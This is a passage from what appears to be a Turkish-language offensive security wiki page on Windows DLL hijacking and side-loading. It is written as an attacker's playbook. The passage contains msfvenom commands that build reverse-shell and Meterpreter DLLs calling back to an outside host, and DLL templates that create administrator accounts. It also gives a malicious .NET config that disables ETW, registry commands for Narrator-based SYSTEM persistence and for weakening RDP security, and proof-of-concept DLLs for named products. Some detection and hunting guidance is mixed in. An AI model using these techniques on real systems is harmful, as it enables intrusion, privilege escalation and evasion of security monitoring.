    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Operasyonel kullanım örneği
- Gerekli işlevleri dışa aktaran veya gerçek DLL’ye vekillik eden kötü amaçlı bir xmllite.dll dosyasını DllPath dizininize yerleştirin.
- Yukarıdaki tekniği kullanarak xmllite.dll dosyasını ada göre aradığı bilinen imzalı bir ikili dosyayı başlatın. Yükleyici, içe aktarılan DLL’yi sağlanan DllPath üzerinden çözer ve DLL’nizi yan yükler.

Bu tekniğin, çok aşamalı yan yükleme zincirlerini yürütmek için gerçek saldırılarda kullanıldığı gözlemlenmiştir: ilk başlatıcı bir yardımcı DLL bırakır; bu DLL daha sonra, saldırganın DLL’sini bir hazırlama dizininden yüklemeye zorlamak için özel bir DllPath ile, Microsoft tarafından imzalanmış ve kaçırılabilir bir ikili dosya başlatır.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>.NET AppDomainManager’ın `.exe.config` aracılığıyla kaçırılması

**.NET Framework** hedeflerinde yan yükleme, uygulamanın bitişiğindeki **`.exe.config`** dosyasını kötüye kullanarak belleğe yama uygulamadan, **`Main()` çağrısından önce** yapılabilir. Saldırgan, yalnızca Win32 DLL arama sırasına güvenmek yerine, meşru bir .NET EXE dosyasını kötü amaçlı bir yapılandırma dosyası ve saldırganın denetimindeki bir veya daha fazla derlemeyle aynı dizine yerleştirir.

İşleyiş zinciri:<sup>[[15]](#references)[[22]](#references)</sup>
1. Ana makine EXE’si başlatılır ve **CLR `<exe>.config` okur**.
2. Yapılandırma, çalışma zamanının saldırganın denetimindeki bir `AppDomainManager` örneği oluşturması için **`<appDomainManagerAssembly>`** ve **`<appDomainManagerType>`** değerlerini ayarlar.
3. Kötü amaçlı yönetici, güvenilir ana makine sürecinin içinde **`Main()` öncesinde kod yürütme** imkânı elde eder.
4. Aynı yapılandırma, CLR’yi önce yerel derlemeleri çözümlemeye zorlayabilir (örneğin `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) ve satır içi yama uygulamadan çalışma zamanı doğrulamasını/telemetrisini zayıflatabilir.

Kampanya tarzı örüntü (yönergeye / CLR sürümüne göre tam iç içe geçme biçimi değişebilir):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Bu neden kullanışlıdır:
- **`<probing privatePath="."/>`** , derleme çözümlemesini uygulama dizininde tutarak klasörü öngörülebilir bir yan yükleme alanına dönüştürür.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** , meşru uygulama mantığı çalışmadan önce, CLR başlatılırken yürütmeyi saldırganın koduna aktarır.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** , tam güven düzeyindeki bir uygulamanın güçlü ad doğrulaması hatası olmadan imzasız veya üzerinde oynanmış derlemeleri yüklemesini sağlayabilir.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** , yayıncı ilkesi yönlendirmelerinin daha yeni derlemelere geçmesini önler.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** , çalışma zamanı seçimini daha deterministik hâle getirir.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** özellikle dikkat çekicidir; çünkü implantın bellekte `EtwEventWrite` üzerinde yama yapması yerine, yapılandırma aracılığıyla **CLR kendi ETW görünürlüğünü devre dışı bırakır** .

Yakın tarihli kampanyalarda görülen operasyonel örüntü:
- 1\. aşama: `setup.exe`, `setup.exe.config` ve yerel derlemeleri bırakır.
- 2\. aşama: Bunları inandırıcı görünen bir **AppData güncelleme** klasörüne kopyalar, ana makineyi `update.exe` gibi bir adla yeniden adlandırır ve **zamanlanmış görev** aracılığıyla yeniden başlatır.
- 3\. aşama: Son RAT DLL’sini/dışa aktarılan işlevi yüklemeden önce yürütme bağlamını (örneğin Görev Zamanlayıcı’dan beklenen üst süreç olan `svchost.exe`) doğrular.

Arama fikirleri:
- Kullanıcının yazabildiği konumlarda, şüpheli bitişik **`.config`** dosyalarıyla birlikte çalışan, imzalı veya başka şekilde meşru **.NET yürütülebilir dosyaları** .
- `.config` dosyalarında **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** veya **`etwEnable enabled="false"`** bulunması.
- Yeniden adlandırılmış güncelleme ikililerini **`%LOCALAPPDATA%`** veya uygulamaya özgü `\bin\update\` dizinlerinden yeniden başlatan zamanlanmış görevler.
- Zamanlanmış bir görevin güvenilir bir .NET ana makinesini başlattığı ve bu ana makinenin kendi dizinindeki satıcıya ait olmayan derlemeleri hemen yüklediği üst/alt süreç zincirleri.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Windows belgelerindeki DLL arama sırası istisnaları

Windows belgelerinde standart DLL arama sırasına ilişkin bazı istisnalar belirtilmiştir:

- Belleğe önceden yüklenmiş bir **DLL ile aynı ada sahip bir DLL** ile karşılaşıldığında sistem olağan arama işlemini atlar. Bunun yerine, bellekteki DLL'ye geri dönmeden önce yönlendirme ve bildirim dosyası olup olmadığını denetler. **Bu senaryoda sistem DLL için arama yapmaz**.
- DLL geçerli Windows sürümü için **bilinen bir DLL** olarak tanındığında sistem, arama sürecini **atlayarak** bilinen DLL'nin kendi sürümünü ve ona bağlı DLL'leri kullanır. **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** kayıt defteri anahtarı, bu bilinen DLL'lerin listesini içerir.
- Bir **DLL'nin bağımlılıkları varsa**, ilk DLL tam yoluyla tanımlanmış olsa bile, bu bağımlı DLL'ler yalnızca **modül adlarıyla** belirtilmiş gibi aranır.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Ayrıcalıkları Yükseltme

**Gereksinimler**:

- **Farklı ayrıcalıklarla** (yatay veya yanal hareket) çalışan ya da çalışacak olan ve **bir DLL'si eksik** bir işlem belirleyin.
- **DLL** 'nin **aranacağı** herhangi bir **dizin** için **yazma erişiminizin** olduğundan emin olun. Bu konum, yürütülebilir dosyanın bulunduğu dizin veya sistem yolundaki bir dizin olabilir.

Bu ön koşullar varsayılan olarak yaygın değildir: ayrıcalıklı yürütülebilir dosyaların genellikle eksik DLL bağımlılıkları olmaz ve standart kullanıcılar normalde sistem arama yolu dizinlerine yazamaz. Ancak yanlış yapılandırılmış ortamlar her iki koşulun da oluşmasına yol açabilir.\
Gereksinimler karşılanıyorsa [UACME](https://github.com/hfiref0x/UACME) projesine göz atın. Temel amacı UAC'yi atlatmak olsa da proje, belirli Windows sürümleri için DLL ele geçirme PoC'leri içerir; bunlar genellikle bulduğunuz yazılabilir dizine uyarlanabilir.

Bir klasördeki **izinlerinizi denetlemek** için şunu çalıştırabilirsiniz:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Ayrıca PATH içindeki tüm klasörlerin **izinlerini denetlemek** için:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Bir yürütülebilir dosyanın içe aktarımlarını ve bir DLL'nin dışa aktarımlarını şu komutla da denetleyebilirsiniz:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

**Sistem Yolu klasörüne** yazma izinleriyle **ayrıcalıkları yükseltmek için DLL ele geçirmeden nasıl yararlanılacağına** ilişkin kapsamlı bir kılavuz için şuraya bakın:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Otomatik araçlar

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)sistem PATH'indeki herhangi bir klasöre yazma izniniz olup olmadığını denetler.\
Bu güvenlik açığını keşfetmeye yarayan diğer ilgi çekici otomatik araçlar arasında **PowerSploit işlevleri** şunlardır: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ ve _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Örnek

İstismar edilebilir bir senaryo bulursanız, başarılı bir istismar için en önemli noktalardan biri, **yürütülebilir dosyanın DLL'den içe aktaracağı tüm işlevleri en azından dışa aktaran bir DLL oluşturmaktır**. Her hâlükârda, DLL ele geçirmenin [Orta Bütünlük düzeyinden Yüksek düzeye **(UAC'yi atlatarak)**](../../authentication-credentials-uac-and-efs/index.html#uac) veya [**Yüksek Bütünlük düzeyinden SYSTEM'e**](../index.html#from-high-integrity-to-system) yükseltmede işe yaradığını unutmayın. DLL ele geçirme yöntemiyle yürütmeye odaklanan bu çalışmada [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows) geçerli bir DLL'nin **nasıl oluşturulacağına** ilişkin bir örnek bulabilirsiniz.\
Ayrıca, **sonraki bölüm**de **şablon** olarak kullanabileceğiniz veya **gerekli olmayan işlevlerin dışa aktarıldığı** bir DLL oluşturmak için yararlı olabilecek bazı **temel DLL kodları** bulabilirsiniz.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**DLL oluşturma ve derleme**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL vekilleme**

Temelde bir **DLL vekili** , **yüklendiğinde kötü amaçlı kodunuzu çalıştırabilen** , aynı zamanda **arayüz sunup** **çalışabilen** **beklendiği gibi** bir DLL'dir ve **tüm çağrıları gerçek kitaplığa iletir**.

[**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) veya [**Spartacus**](https://github.com/Accenture/Spartacus) aracıyla, vekillemek istediğiniz **bir çalıştırılabilir dosya belirtebilir ve kitaplığı seçebilirsiniz** ve **vekilleştirilmiş bir DLL oluşturabilir** ya da **DLL'yi belirterek** **vekilleştirilmiş bir DLL oluşturabilirsiniz**.

### **Meterpreter**

**Geri bağlantılı kabuk al (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Meterpreter al (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Kullanıcı oluştur (x86, x64 sürümünü bulamadım):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Kendinizinki

Birçok durumda derlediğiniz DLL, **kurban sürecin içe aktardığı tüm işlevleri dışa aktarmalıdır**. Gerekli bir dışa aktarma eksikse ikili dosya bu işlevi çözümlenemediğinden istismar başarısız olur.

<details>
<summary>C DLL şablonu (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Kullanıcı oluşturma içeren C++ DLL örneği</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>İş parçacığı giriş noktasına sahip alternatif C DLL</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>Dışa aktarma tetiklemeli başlatma içeren NativeAOT DLL

Kendi kendine yeterli bir **.NET NativeAOT paylaşımlı kitaplığı** , açıkça bir `DllMain` uygulamadan, bırakılan yerel DLL olarak kullanılabilir. Statik C# yöntemlerini `[UnmanagedCallersOnly(EntryPoint = "...")]` ile dışa aktarın; yerel ana bilgisayar, derleyici tarafından oluşturulan bu giriş noktalarından birini çağırdığında NativeAOT modülü başlatır ve dışa aktarılan C# kodundan önce bir `[ModuleInitializer]` yöntemi çalışır. Çıktı için ayrıca bir .NET çalışma zamanı yüklenmesi gerekmez.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL'nin yine de seçilen ana bilgisayarın çağırdığı **dışa aktarma adlarına ve ABI uyumlu imzalara** sahip olması gerekir. Başlatmayı tetiklemek için asgari taslaklar yeterli olabilir; ancak eksik dışa aktarmalar yüklemeyi engelleyebilir ve hatalı bir imza çağrıyı bozabilir. Ana bilgisayarın içe aktardıklarını listeleyin ve çıktıyı, ana bilgisayarın beklediği bağımlılık adıyla yeniden adlandırmadan önce `dumpbin /exports payload.dll` ile doğrulayın.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Asgari NativeAOT dışa aktarımlı DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Projeyi kendi kendine yeterli bir Windows yerel paylaşımlı kitaplığı olarak yapılandırın:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Yeniden adlandırılmış DLL’yi kopyalanmış, güvenlik açığı bulunan yürütülebilir dosyanın yanına yerleştirin ve ana bilgisayarı uyumlu dışa aktarımı çağıran kod yolu üzerinden başlatın. Bu başlatıcı yaklaşımı, karmaşık işleri doğrudan `DllMain` içine yerleştirmekten kaçınır; ancak yan yükleme ön koşulları değişmez: yükleyici bağımlılığı ada göre çözümlemeli, uygulama dizinini seçmeli, ve bağımlılığı önce KnownDLLs, önceden yüklenmiş bir modül, SxS yeniden yönlendirmesi veya kısıtlı `LOAD_LIBRARY_SEARCH_*` bayrakları aracılığıyla karşılamamalıdır.<sup>[[26]](#references)[[30]](#references)</sup>

Geleneksel yerel şablonlar için [Windows C yükleri](../windows-c-payloads.md) sayfasına bakın. Yan yüklenen bir ilk aşama daha sonra [süreç boşaltma](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe) gerçekleştirebilir; ancak bu, DLL çözümlemenin bir parçası değil, ayrı bir enjeksiyon tekniğidir.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Tespit: DLL taklidi kitaplık yüklemeleri

Elastic Defend 9.5.0, yüklenen dosya Microsoft imzalı değilse ve dosya adı Elastic’in önbelleğe alınmış Windows/sistem DLL adları envanteriyle çakışıyorsa, kitaplık yükleme olayını `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` ile zenginleştirir. Bu sayede dosya adı envanteri, sistem konumu ve imza analizi uç nokta sensörüne taşınır; dolayısıyla temel EQL şu şekilde sadeleştirilebilir:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Bu zenginleştirmeyi tek başına kanıt olarak değil, yüksek değerli bir inceleme başlangıç noktası olarak değerlendirin. İmzalı bir ana bilgisayar DLL’yi kendi **kullanıcı tarafından yazılabilir** dizininden yüklediğinde, DLL imzasız/güvenilmeyen olduğunda ve `dll.Ext.relative_file_creation_time` dosyanın yüklemeden kısa süre önce oluşturulduğunu gösterdiğinde güven düzeyini artırın. Hariç tutmaları tam yayıncı + ana bilgisayar süreci + kurulum yolu ile sınırlandırın; meşru yükleyiciler ve uygulamalar sistem benzeri adlara sahip özel kitaplıklar içerebileceğinden, çakışan bir DLL adını genel olarak bastırmayın.<sup>[[26]](#references)</sup>

Bu zenginleştirmeye sahip olmayan sensörlerde, çakışan bir DLL adını sistem dışı bir yükleme yolu, Microsoft imzasının bulunmaması veya güvenilmez olması ve dosya oluşturma ile yükleme arasındaki kısa süreyle ilişkilendirerek davranışı yaklaşık olarak tespit edin. Bunun için güncel bir DLL adı envanteri ve `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` ile onaylanmış diğer dağıtım yollarına yönelik dar kapsamlı hariç tutmalar gerekir.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Vaka İncelemesi: Narrator OneCore TTS Yerelleştirme DLL’si Ele Geçirme (Erişilebilirlik/AT’ler)

Windows Narrator.exe, başlangıçta hâlâ tahmin edilebilir, dile özgü bir yerelleştirme DLL’sini arar; bu DLL, keyfî kod yürütme ve kalıcılık için ele geçirilebilir.<sup>[[7]](#references)</sup>

Temel bilgiler
- Arama yolu (mevcut derlemeler): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Eski yol (önceki derlemeler): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- OneCore yolunda saldırganın denetimindeki yazılabilir bir DLL varsa, DLL yüklenir ve `DllMain(DLL_PROCESS_ATTACH)` yürütülür. Dışa aktarımlar gerekmez.

Procmon ile keşif
- Filtre: `Process Name is Narrator.exe` ve `Operation is Load Image` veya `CreateFile`.
- Narrator’ı başlatın ve yukarıdaki yola yönelik yükleme girişimini gözlemleyin.

Asgari DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC sessizliği
- Saf bir ele geçirme girişimi arayüzde ses veya vurgulama oluşturur. Sessiz kalmak için, bağlanırken Narrator iş parçacıklarını listeleyin, ana iş parçacığını (`OpenThread(THREAD_SUSPEND_RESUME)`) açıp `SuspendThread` ile askıya alın; devam etmek için kendi iş parçacığınızı kullanın. Tam kod için PoC'ye bakın.<sup>[[8]](#references)</sup>

Accessibility yapılandırması aracılığıyla tetikleme ve kalıcılık
- Kullanıcı bağlamı (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Yukarıdakilerle, Narrator'ı başlatmak yerleştirilen DLL'yi yükler. Güvenli masaüstünde (oturum açma ekranında), Narrator'ı başlatmak için CTRL+WIN+ENTER tuşlarına basın; DLL'niz güvenli masaüstünde SYSTEM olarak çalışır.

RDP ile tetiklenen SYSTEM çalıştırması (yatay hareket)
- Klasik RDP güvenlik katmanına izin ver: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Ana bilgisayara RDP ile bağlanın, oturum açma ekranında Narrator'ı başlatmak için CTRL+WIN+ENTER tuşlarına basın; DLL'niz güvenli masaüstünde SYSTEM olarak çalışır.
- RDP oturumu kapandığında çalıştırma durur; hızla enjeksiyon yapın/başka bir sürece geçiş yapın.

Kendi Accessibility aracınızı getirin (BYOA)
- Yerleşik bir Accessibility Tool (AT) kayıt defteri girdisini (ör. CursorIndicator) kopyalayıp rastgele bir ikili dosyayı/DLL'yi gösterecek şekilde düzenleyebilir, içe aktarabilir ve ardından `configuration` değerini bu AT adına ayarlayabilirsiniz. Bu, Accessibility çerçevesi altında rastgele kod çalıştırılmasını sağlar.

Notlar
- `%windir%\System32` dizinine yazmak ve HKLM değerlerini değiştirmek yönetici hakları gerektirir.
- Yükün tüm mantığı `DLL_PROCESS_ATTACH` içinde bulunabilir; dışa aktarımlar gerekmez.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Vaka İncelemesi: CVE-2025-1729 - TPQMAssistant.exe Kullanılarak Ayrıcalık Yükseltme

Bu vaka, Lenovo'nun TrackPoint Quick Menu'sündeki (`TPQMAssistant.exe`) **Gölge DLL Ele Geçirme** tekniğini gösterir; bu durum **CVE-2025-1729** olarak izlenmektedir.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Güvenlik Açığının Ayrıntıları

- **Bileşen**: `TPQMAssistant.exe`, `C:\ProgramData\Lenovo\TPQM\Assistant\` konumunda bulunur.
- **Zamanlanmış Görev**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` her gün 09.30'da, oturum açmış kullanıcının bağlamında çalışır.
- **Dizin İzinleri**: `CREATOR OWNER` tarafından yazılabilir; bu sayede yerel kullanıcılar istedikleri dosyaları bırakabilir.
- **DLL Arama Davranışı**: Önce çalışma dizininden `hostfxr.dll`'yi yüklemeye çalışır ve dosya yoksa "NAME NOT FOUND" kaydını tutar; bu, yerel dizinde aramaya öncelik verildiğini gösterir.

### <span class="translation-source-anchor" id="exploit-implementation"></span>İstismar Uygulaması

Saldırgan, aynı dizine kötü amaçlı bir `hostfxr.dll` saplaması yerleştirerek eksik DLL'den yararlanabilir ve kullanıcının bağlamında kod çalıştırabilir:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Saldırı Akışı

1. Standart kullanıcı olarak `hostfxr.dll` dosyasını `C:\ProgramData\Lenovo\TPQM\Assistant\` dizinine bırakın.
2. Zamanlanmış görevin, geçerli kullanıcının bağlamında 09.30'da çalışmasını bekleyin.
3. Görev yürütüldüğünde yönetici oturum açmışsa, kötü amaçlı DLL yönetici oturumunda orta bütünlük düzeyinde çalışır.
4. Orta bütünlük düzeyinden SYSTEM ayrıcalıklarına yükseltmek için bilinen UAC atlatma tekniklerini zincirleme kullanın.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Vaka İncelemesi: MSI CustomAction Bırakıcı + İmzalı Ana Bilgisayar Üzerinden DLL Yan Yükleme (wsc_proxy.exe)

Tehdit aktörleri, yükleri güvenilir ve imzalı bir süreç altında çalıştırmak için MSI tabanlı bırakıcıları DLL yan yüklemeyle sık sık birlikte kullanır.<sup>[[10]](#references)</sup>

Saldırı zincirine genel bakış
- Kullanıcı MSI dosyasını indirir. GUI kurulumu sırasında bir CustomAction sessizce çalışır (ör. LaunchApplication veya bir VBScript eylemi) ve sonraki aşamayı gömülü kaynaklardan yeniden oluşturur.
- Bırakıcı, meşru ve imzalı bir EXE ile kötü amaçlı bir DLL'yi aynı dizine yazar (örnek ikili: Avast imzalı wsc_proxy.exe + saldırganın kontrolündeki wsc.dll).
- İmzalı EXE başlatıldığında Windows'un DLL arama sırası, önce çalışma dizinindeki wsc.dll dosyasını yükler ve saldırganın kodunu imzalı bir üst süreç altında çalıştırır (ATT&CK T1574.001).

MSI analizi (nelere bakılmalı)
- CustomAction tablosu:
  - Yürütülebilir dosyaları veya VBScript'i çalıştıran girdileri arayın. Şüpheli bir örüntü: arka planda gömülü bir dosyayı çalıştıran LaunchApplication.
  - Orca'da (Microsoft Orca.exe) CustomAction, InstallExecuteSequence ve Binary tablolarını inceleyin.
- MSI CAB dosyasındaki gömülü/bölünmüş yükler:
  - Yönetimsel çıkarma: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Ya da lessmsi kullanın: lessmsi x package.msi C:\out
  - VBScript CustomAction tarafından birleştirilip şifresi çözülen birden çok küçük parçayı arayın. Yaygın akış:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

wsc_proxy.exe ile uygulamalı yan yükleme
- Bu iki dosyayı aynı klasöre bırakın:
  - wsc_proxy.exe: Meşru, imzalı bir ana bilgisayar (Avast). Süreç, kendi dizininde ada göre wsc.dll dosyasını yüklemeye çalışır.
  - wsc.dll: Saldırganın DLL'si. Belirli dışa aktarımlar gerekmiyorsa DllMain yeterli olabilir; aksi takdirde bir vekil DLL oluşturup yükü DllMain içinde çalıştırırken gerekli dışa aktarımları orijinal kitaplığa yönlendirin.
- En küçük işlevsel DLL yükünü oluşturun:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Dışa aktarım gereksinimleri için, yükünüzü de çalıştıran yönlendirme DLL'si oluşturmak üzere bir vekil oluşturma çerçevesi (ör. DLLirant/Spartacus) kullanın.

- Bu teknik, ana makine ikilisinin DLL ad çözümlemesine dayanır. Ana makine mutlak yollar veya güvenli yükleme bayrakları (ör. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories) kullanıyorsa, ele geçirme başarısız olabilir.
- KnownDLLs, SxS ve yönlendirilmiş dışa aktarımlar öncelik sırasını etkileyebilir; ana makine ikilisi ve dışa aktarım kümesi seçilirken bunlar dikkate alınmalıdır.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>İmzalı üçlüler + şifrelenmiş yükler (ShadowPad vaka incelemesi)

